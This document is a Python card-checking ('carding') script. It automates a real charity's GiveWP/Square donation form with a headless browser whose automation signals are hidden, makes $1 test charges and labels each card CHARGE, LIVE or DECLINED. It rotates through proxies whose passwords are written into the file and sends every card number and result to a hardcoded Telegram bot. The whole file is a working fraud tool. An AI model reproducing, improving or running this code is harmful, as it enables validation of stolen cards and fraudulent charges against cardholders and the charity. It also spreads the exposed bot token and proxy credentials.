#!/usr/bin/env python3
# ============================================================
#  sq_fast.py — Square smart-wait checker + proxy tester
#  Sends live progress to Telegram
# ============================================================

import re
import time
import json
import sys
import asyncio
import httpx

from faker import Faker
from playwright.async_api import async_playwright

fake = Faker()

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

SQUARE_URL = "https://www.andrewscenter.com/donate/"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")

PROXIES = [
    "175.29.135.7:5433:5K05CT880J2D:VE1MSDRGFDZB",
    "us-nyc.pvdata.host:8080:xdTAwxgHVvgQATDpCQExmfYY:Nirvana12",
    "in-ban.pvdata.host:8080:g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2",
    "fr-par.pvdata.host:8080:xdTAwxgHVvgQATDpCQExmfYY:Nirvana12",
    "jp-tok.pvdata.host:8080:g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2",
    "it-mil.pvdata.host:8080:xdTAwxgHVvgQATDpCQExmfYY:Nirvana12",
    "se-sto.pvdata.host:8080:xdTAwxgHVvgQATDpCQExmfYY:Nirvana12",
    "es-mad.pvdata.host:8080:xdTAwxgHVvgQATDpCQExmfYY:Nirvana12",
    "se-got.pvdata.host:8080:xdTAwxgHVvgQATDpCQExmfYY:Nirvana12",
    "kr-seo.pvdata.host:8080:g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2",
    "uk-free-proxy.g-w.info:59782:meetthejack:8ohlsid7hlPenEdsAbQ",
    "bul2.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
    "sp1.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
    "181.177.75.209:8800:213287:jP3gx6hBPhN",
    "181.177.72.155:8800:213287:jP3gx6hBPhN",
    "181.177.75.83:8800:213287:jP3gx6hBPhN",
    "181.177.75.131:8800:213287:jP3gx6hBPhN",
    "de-free-proxy.g-w.info:59784:smoothysuck:ublIUnbiybkvDfgg",
    "9.236.133.23:45765:valorbotP818i:iTR3ZMI5Efw6",
    "181.177.72.113:8800:213287:jP3gx6hBPhN",
    "pg.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
    "ca-free-proxy.g-w.info:59785:diehard33:3liubjnixc8456789i",
    "s3.airproxy.io:40502:alphalead:xym7SLXRhS3LBG",
    "us-free-proxy.g-w.info:59781:user3proxyserver:huccuAn_oc7o87hubhjYY",
    "175.29.133.8:5433:799JRELTBPAE:F7BQ7D3EQSQA",
    "179.61.252.128:21300:bryanmopo45082:LybCY3F32",
    "154.9.131.106:45378:matwilland:T68DKKgz7c",
    "102.129.151.204:1103:user205740:8f39bh",
    "23.188.208.26:58049:MamunBoss:Update_Verizon",
    "185.192.124.108:4443:user:passwrd",
    "45.145.162.63:58536:nWtrJqsb:RYYEE72Y",
    "103.204.108.142:12345:naveed:Qwerty_123ABC",
    "194.33.9.114:64170:nWtrJqsb:RYYEE72Y",
    "194.33.9.136:49520:nWtrJqsb:RYYEE72Y",
]

PROXY_TIMEOUT_MS = 30_000
PROXY_CONCURRENCY = 4


def log(msg):
    print(f"[SQ] {msg}", flush=True)


async def tg(text):
    try:
        async with httpx.AsyncClient(timeout=30) as c:
            await c.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


def parse_proxy_str(s):
    parts = s.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return {"host": host, "port": port, "user": user, "pw": pw,
                "url": f"http://{user}:{pw}@{host}:{port}"}
    elif len(parts) == 2:
        host, port = parts
        return {"host": host, "port": port, "user": None, "pw": None,
                "url": f"http://{host}:{port}"}
    return None


def to_playwright_proxy(p):
    cfg = {"server": f"http://{p['host']}:{p['port']}"}
    if p.get("user"):
        cfg["username"] = p["user"]
        cfg["password"] = p["pw"]
    return cfg


# ══════════════════════════════════════════════════════════════
#  Square check (smart waits)
# ══════════════════════════════════════════════════════════════

async def _wait_frame(page, url_part, timeout_s, poll_ms=150):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for f in page.frames:
            if url_part in (f.url or ""):
                return f
        await page.wait_for_timeout(poll_ms)
    return None


async def _wait_child_frame(frame, name_part, timeout_s, poll_ms=150):
    deadline = time.time() + timeout_s
    np = name_part.lower()
    while time.time() < deadline:
        for f in frame.child_frames:
            n = ((f.name or "") + " " + (f.url or "")).lower()
            if np in n:
                return f
        await frame.wait_for_timeout(poll_ms)
    return None


async def check_square_fast(card_full, debug=False, target_url=SQUARE_URL,
                            proxy=None, tg_updates=True):
    t_start = time.time()
    timings = {}
    result = {"ok": False, "status": "ERROR", "message": "",
              "card": card_full, "elapsed": 0.0, "timings": timings}

    parts = card_full.replace("/", "|").split("|")
    if len(parts) < 4:
        result["message"] = "invalid card format"
        result["elapsed"] = round(time.time() - t_start, 2)
        return result
    cn, em, ey, cv = (p.strip() for p in parts[:4])
    exp_str = f"{int(em):02d}/{str(ey)[-2:]}"

    first_name, last_name, email = "Brop", "Wafa", "wafabro657@gmail.com"
    address1, address2 = "W23 W 236th Ave", "Kensington Gardens"
    city, state, zip_code = "Schneider", "CA", "90011"
    amount = "1"

    async def _t(label, t0, extra=""):
        dt = round(time.time() - t0, 2)
        timings[label] = dt
        line = f"⏱ {label}: {dt}s {extra}".strip()
        log(line)
        if tg_updates:
            await tg(line)

    if tg_updates:
        await tg(f"🚀 square check start\ncard: {card_full}\nproxy: {proxy['server'] if proxy else 'direct'}")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox",
                  "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-blink-features=AutomationControlled",
                  "--window-size=540,1170"],
        )
        try:
            ctx_kwargs = dict(
                user_agent=UA, viewport={"width": 540, "height": 1170},
                locale="en-US", timezone_id="America/New_York",
                device_scale_factor=2, is_mobile=True, has_touch=True,
                ignore_https_errors=True,
            )
            if proxy:
                ctx_kwargs["proxy"] = proxy
            ctx = await browser.new_context(**ctx_kwargs)
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
            """)
            page = await ctx.new_page()

            captured = {"nonce": None}
            response_data = {"checkout_response": None}

            async def on_request(req):
                if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                    try:
                        post = req.post_data
                        if post:
                            m = re.search(r'"(cnon:[^"]+)"', post)
                            if m:
                                captured["nonce"] = m.group(1)
                    except Exception:
                        pass

            async def on_response(resp):
                try:
                    if "givewp-route=donate" in resp.url:
                        response_data["checkout_response"] = await resp.text()
                except Exception:
                    pass

            async def intercept_donate(route):
                request = route.request
                if "givewp-route=donate" in request.url and request.method == "POST":
                    pd = request.post_data or ""
                    mod = re.sub(r'(name="donationType"\r\n\r\n)[^\r\n]+', r'\1single', pd)
                    mod = re.sub(r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+', r'\1one-time', mod)
                    mod = re.sub(r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+', r'\g<1>1', mod)
                    mod = re.sub(r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+', r'\g<1>0', mod)
                    if mod != pd:
                        await route.continue_(post_data=mod)
                    else:
                        await route.continue_()
                else:
                    await route.continue_()

            page.on("request", on_request)
            page.on("response", on_response)
            await ctx.route("**/*givewp-route=donate*", intercept_donate)

            # goto
            t0 = time.time()
            await page.goto(target_url, wait_until="domcontentloaded", timeout=45_000)
            await _t("goto", t0)

            # givewp iframe
            t0 = time.time()
            give_frame = await _wait_frame(page, "givewp-route=donation-form-view", 10)
            if not give_frame:
                log("no iframe after goto — reloading")
                if tg_updates:
                    await tg("↻ reload (iframe not found)")
                await page.reload(wait_until="domcontentloaded", timeout=45_000)
                give_frame = await _wait_frame(page, "givewp-route=donation-form-view", 12)
            await _t("iframe", t0)
            if not give_frame:
                result["message"] = "GiveWP iframe not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates:
                    await tg(f"❌ iframe not found ({result['elapsed']}s)")
                return result

            # one-time
            t0 = time.time()
            clicked = False
            for sel in ['button:has-text("One Time")', 'label:has-text("One Time")',
                        'div[role="radio"]:has-text("One Time")', 'span:has-text("One Time")',
                        'li:has-text("One Time")', '[data-value="one-time"]',
                        'input[value="one-time"]']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click(timeout=2000)
                        clicked = True
                        break
                except Exception:
                    continue
            if not clicked:
                try:
                    await give_frame.evaluate("""() => {
                        for (const el of document.querySelectorAll('*')) {
                            if ((el.innerText || '').trim() === 'One Time' && el.children.length === 0) {
                                el.click(); return true;
                            }
                        }
                        return false;
                    }""")
                except Exception:
                    pass
            await _t("one_time", t0)

            # amount
            t0 = time.time()
            for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.scroll_into_view_if_needed()
                        await loc.click()
                        await loc.fill("")
                        await loc.type(amount, delay=20)
                        break
                except Exception:
                    continue
            await _t("amount", t0)

            # donate click
            t0 = time.time()
            for sel in ['button[type="submit"]:has-text("Donate now")',
                        'button:has-text("Donate now")', 'button[type="submit"]']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0 and await btn.is_enabled():
                        await btn.click(timeout=4000)
                        break
                except Exception:
                    continue
            await _t("donate_click", t0)

            # step 2
            t0 = time.time()
            try:
                await give_frame.wait_for_function("""() => {
                    const steps = document.querySelectorAll('.givewp-donation-form__step');
                    for (const s of steps) {
                        if (s.className.includes('--visible') && !s.className.includes('--start')) {
                            if (s.querySelector('input[name="firstName"]')) return true;
                        }
                    }
                    return false;
                }""", timeout=20_000, polling=150)
            except Exception:
                pass
            await _t("step2_wait", t0)

            # name/email
            t0 = time.time()
            for sel, val in [('input[name="firstName"]', first_name),
                             ('input[name="lastName"]', last_name),
                             ('input[name="email"]', email)]:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click()
                        await loc.fill("")
                        await loc.type(val, delay=15)
                except Exception:
                    pass
            await _t("name_fill", t0)

            # continue
            t0 = time.time()
            for sel in ['button[type="submit"]:has-text("Continue")',
                        'button:has-text("Continue")', 'button[type="submit"]']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0 and await btn.is_enabled():
                        await btn.click(timeout=4000)
                        break
                except Exception:
                    continue
            await _t("continue_click", t0)

            # step 3
            t0 = time.time()
            try:
                await give_frame.wait_for_function("""() => {
                    const steps = document.querySelectorAll('.givewp-donation-form__step');
                    for (const s of steps) {
                        if (s.className.includes('--visible')) {
                            if (s.querySelector('input[name="address1"]')) return true;
                        }
                    }
                    return false;
                }""", timeout=20_000, polling=150)
            except Exception:
                pass
            await _t("step3_wait", t0)

            # address
            t0 = time.time()
            try:
                await give_frame.select_option('select[name="country"]', "US", timeout=2500)
            except Exception:
                pass
            try:
                await give_frame.wait_for_function("""() => {
                    const s = document.querySelector('select[name="state"]');
                    return s && s.options && s.options.length > 2;
                }""", timeout=4000, polling=150)
            except Exception:
                pass
            for sel, val in [('input[name="address1"]', address1),
                             ('input[name="address2"]', address2),
                             ('input[name="city"]', city),
                             ('input[name="zip"]', zip_code)]:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click()
                        await loc.fill("")
                        await loc.type(val, delay=15)
                except Exception:
                    pass
            for sel in ['select[name="state"]', 'select[autocomplete="address-level1"]']:
                try:
                    s = give_frame.locator(sel).first
                    if await s.count() > 0:
                        await s.select_option(state, timeout=2500)
                        break
                except Exception:
                    continue
            try:
                await give_frame.check('input#square', timeout=2500)
            except Exception:
                pass
            await _t("address_fill", t0)

            # card iframe
            t0 = time.time()
            card_frame = await _wait_child_frame(give_frame, "single-card", 15, poll_ms=150)
            await _t("card_iframe", t0)
            if not card_frame:
                result["message"] = "card iframe not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates:
                    await tg("❌ card iframe not found")
                return result

            # type card
            t0 = time.time()

            async def type_card(selectors, value):
                for sel in selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.keyboard.press("Control+A")
                            await page.keyboard.press("Delete")
                            await page.keyboard.type(value, delay=40)
                            await page.keyboard.press("Tab")
                            return True
                    except Exception:
                        continue
                return False

            await type_card(['#cardNumber', 'input[name="cardNumber"]'], cn)
            await type_card(['#expirationDate', 'input[name="expirationDate"]'], exp_str)
            await type_card(['#cvv', 'input[name="cvv"]'], cv)

            for sel in ['#postalCode', 'input[name="postalCode"]', 'input[name="postal_code"]',
                        'input[autocomplete="postal-code"]', 'input[placeholder*="postal" i]',
                        'input[placeholder*="zip" i]', 'input[id*="postal" i]', 'input[id*="zip" i]']:
                try:
                    loc = card_frame.locator(sel).first
                    if await loc.count() > 0 and await loc.is_visible():
                        await loc.click()
                        await page.keyboard.type(zip_code, delay=40)
                        await page.keyboard.press("Tab")
                        break
                except Exception:
                    continue
            await _t("card_type", t0)

            # nonce wait
            t0 = time.time()
            try:
                await give_frame.wait_for_function("""() => {
                    for (const inp of document.querySelectorAll('input')) {
                        if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return true;
                    }
                    return false;
                }""", timeout=25_000, polling=150)
                val = await give_frame.evaluate("""() => {
                    for (const inp of document.querySelectorAll('input')) {
                        if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return inp.value;
                    }
                    return null;
                }""")
                if val:
                    captured["nonce"] = val
            except Exception:
                pass
            await _t("nonce_wait", t0,
                     extra=f"(nonce={'yes' if captured['nonce'] else 'no'})")

            # submit
            t0 = time.time()
            submitted = False
            for sel in ['button[type="submit"]:has-text("Donate now")',
                        'button[type="submit"]', 'button:has-text("Donate now")']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0 and await btn.is_enabled():
                        await btn.click(timeout=4000)
                        submitted = True
                        break
                except Exception:
                    continue
            await _t("submit", t0)
            if not submitted:
                result["message"] = "submit button not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates:
                    await tg("❌ submit button not found")
                return result

            # response wait
            t0 = time.time()
            deadline = time.time() + 60
            while time.time() < deadline:
                if response_data["checkout_response"]:
                    break
                await asyncio.sleep(0.2)
            await _t("response_wait", t0,
                     extra=f"(got={'yes' if response_data['checkout_response'] else 'no'})")

            # parse
            if response_data["checkout_response"]:
                try:
                    j = json.loads(response_data["checkout_response"])
                    if j.get("type") == "redirect":
                        rurl = str(j.get("data", {}).get("redirectUrl", ""))
                        if "confirmation-receipt" in rurl:
                            rid = rurl.split("receipt-id=")[-1][:16] if "receipt-id=" in rurl else ""
                            result.update({"ok": True, "status": "CHARGE",
                                           "message": f"CHARGE 1.00$ (receipt: {rid})",
                                           "redirect_url": rurl})
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": f"redirect: {rurl[:100]}"})
                    else:
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})
                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                im = re.search(r"'([A-Z_]+)'", msg)
                                ic = im.group(1) if im else code
                                ic_up = str(ic).upper()
                                msg_up = str(msg).upper()
                                if "INSUFFICIENT" in ic_up or "INSUFFICIENT_FUNDS" in msg_up:
                                    result.update({"ok": True, "status": "LIVE",
                                                   "message": "INSUFFICIENT_FUNDS",
                                                   "error_code": ic, "detail": msg})
                                else:
                                    result.update({"ok": False, "status": "DECLINED",
                                                   "message": ic, "error_code": ic, "detail": msg})
                                break
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": str(data)[:200] or "unknown"})
                except Exception as e:
                    result.update({"ok": False, "status": "DECLINED",
                                   "message": f"parse error: {e}"})
            else:
                result.update({"ok": False, "status": "DECLINED",
                               "message": "no response captured"})

            result["elapsed"] = round(time.time() - t_start, 2)
            if tg_updates:
                emoji = {"CHARGE": "🔥", "LIVE": "💵", "DECLINED": "❌", "ERROR": "⚠️"}.get(result["status"], "?")
                await tg(
                    f"{emoji} square result\n"
                    f"card: {card_full}\n"
                    f"status: {result['status']}\n"
                    f"msg: {result['message']}\n"
                    f"total: {result['elapsed']}s"
                )
            return result
        finally:
            try:
                await browser.close()
            except Exception:
                pass


# ══════════════════════════════════════════════════════════════
#  Proxy test
# ══════════════════════════════════════════════════════════════

async def test_one_proxy(browser, proxy_str, target_url=SQUARE_URL):
    p = parse_proxy_str(proxy_str)
    if not p:
        return {"proxy": proxy_str, "ok": False, "err": "parse"}
    label = f"{p['host']}:{p['port']}"
    t0 = time.time()
    ctx = None
    try:
        ctx = await browser.new_context(
            proxy=to_playwright_proxy(p),
            user_agent=UA,
            viewport={"width": 540, "height": 1170},
            locale="en-US",
            timezone_id="America/New_York",
            ignore_https_errors=True,
        )
        page = await ctx.new_page()
        resp = await page.goto(target_url, wait_until="domcontentloaded",
                               timeout=PROXY_TIMEOUT_MS)
        status = resp.status if resp else None
        title = await page.title()
        elapsed = time.time() - t0
        t_low = (title or "").lower()
        ok = status is not None and status < 400 and (
            "andrews" in t_low or "donat" in t_low or len(title or "") > 0
        )
        return {
            "proxy": label, "url": p["url"], "ok": ok,
            "status": status, "title": (title or "")[:60],
            "elapsed": round(elapsed, 2),
            "err": None if ok else f"status={status}",
        }
    except Exception as e:
        return {
            "proxy": label, "url": p["url"], "ok": False,
            "status": None, "title": "",
            "elapsed": round(time.time() - t0, 2),
            "err": f"{type(e).__name__}: {str(e)[:120]}",
        }
    finally:
        if ctx:
            try:
                await ctx.close()
            except Exception:
                pass


async def test_proxies(target_url=SQUARE_URL, tg_updates=True):
    if tg_updates:
        await tg(f"🔍 proxy test start — {len(PROXIES)} proxies → {target_url}")
    log(f"probing {len(PROXIES)} proxies")

    results = []
    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox",
                  "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-blink-features=AutomationControlled"],
        )
        try:
            sem = asyncio.Semaphore(PROXY_CONCURRENCY)

            async def run_one(proxy_str, idx):
                async with sem:
                    r = await test_one_proxy(browser, proxy_str, target_url)
                    r["idx"] = idx
                    if r["ok"]:
                        msg = f"✓ [{idx}/{len(PROXIES)}] {r['proxy']} {r['elapsed']}s status={r['status']} title='{r['title']}'"
                        log(msg)
                        if tg_updates:
                            await tg(f"✓ WORKING\n{r['url']}\n{r['elapsed']}s")
                    else:
                        log(f"✗ [{idx}/{len(PROXIES)}] {r['proxy']} "
                            f"{(r.get('err') or '')[:80]}")
                    results.append(r)
                    return r

            await asyncio.gather(*[run_one(p, i + 1)
                                   for i, p in enumerate(PROXIES)])
        finally:
            await browser.close()

    ok = [r for r in results if r["ok"]]
    ok.sort(key=lambda r: r["elapsed"])

    lines = ["=== SQ PROXY TEST RESULTS ===",
             f"total: {len(results)}",
             f"working: {len(ok)}",
             ""]
    if ok:
        lines.append("✅ WORKING (sorted by speed):")
        for r in ok:
            lines.append(f"  {r['url']}  {r['elapsed']}s")
    else:
        lines.append("❌ no working proxies")

    summary = "\n".join(lines)
    log(summary)
    if tg_updates:
        await tg(summary[:4000])

    with open("sq_proxy_results.json", "w") as f:
        json.dump(results, f, indent=2)
    log("saved sq_proxy_results.json")
    return ok


# ══════════════════════════════════════════════════════════════
#  Main
# ══════════════════════════════════════════════════════════════

async def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "both"

    if mode in ("proxies", "both"):
        log("=== PHASE 1: proxy test ===")
        await tg("📦 PHASE 1 — proxy test")
        await test_proxies()

    if mode in ("check", "both"):
        log("=== PHASE 2: square check ===")
        await tg("📦 PHASE 2 — square check")
        card = sys.argv[2] if len(sys.argv) > 2 else "4111111111111111|12|2027|123"
        res = await check_square_fast(card, debug=True, tg_updates=True)
        print(f"\n[RESULT] status: {res['status']} | {res['message']} | {res['elapsed']}s",
              flush=True)
        print("[TIMINGS]:", flush=True)
        for k, v in sorted(res["timings"].items(), key=lambda x: -x[1]):
            print(f"   {k}: {v}s", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
